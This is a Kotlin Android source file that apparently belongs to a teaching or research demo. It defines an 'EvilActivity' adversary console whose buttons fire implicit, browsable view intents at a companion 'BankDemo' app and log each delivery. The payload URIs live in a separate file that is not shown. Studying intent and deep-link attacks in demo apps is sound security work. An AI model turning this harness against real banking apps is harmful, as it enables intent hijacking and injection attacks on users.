package com.group6.evildemo

import android.content.ActivityNotFoundException
import android.content.Intent
import android.net.Uri
import android.os.Bundle
import android.widget.Button
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import com.group6.evildemo.util.EvilLog

/** Attacker UI: all delivery uses IMPLICIT intents, allowing OS routing to decide. */
class EvilActivity : AppCompatActivity() {
    private lateinit var log: TextView

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(48, 48, 48, 48)
        }
        root.addView(TextView(this).apply {
            text = "EvilDemo — adversary console\nFires implicit intents at BankDemo."
            textSize = 16f
            setPadding(0, 0, 0, 24)
        })
        Payloads.all.forEach { (label, makeUri) ->
            root.addView(Button(this).apply {
                text = label
                setOnClickListener { fire(makeUri()) }
            })
        }
        log = TextView(this).apply {
            setPadding(0, 24, 0, 0)
            text = "Delivery log:\n"
        }
        root.addView(log)
        setContentView(ScrollView(this).apply { addView(root) })
    }

    private fun fire(uriString: String) {
        val intent = Intent(Intent.ACTION_VIEW, Uri.parse(uriString)).apply {
            addCategory(Intent.CATEGORY_BROWSABLE)
            flags = Intent.FLAG_ACTIVITY_NEW_TASK
        }
        try {
            startActivity(intent)
            EvilLog.sent(uriString)
            append("SENT  $uriString")
        } catch (e: ActivityNotFoundException) {
            EvilLog.failed(uriString, e.message ?: "no_handler")
            append("NO HANDLER  $uriString")
        }
    }

    private fun append(line: String) {
        log.append("\n$line")
    }
}
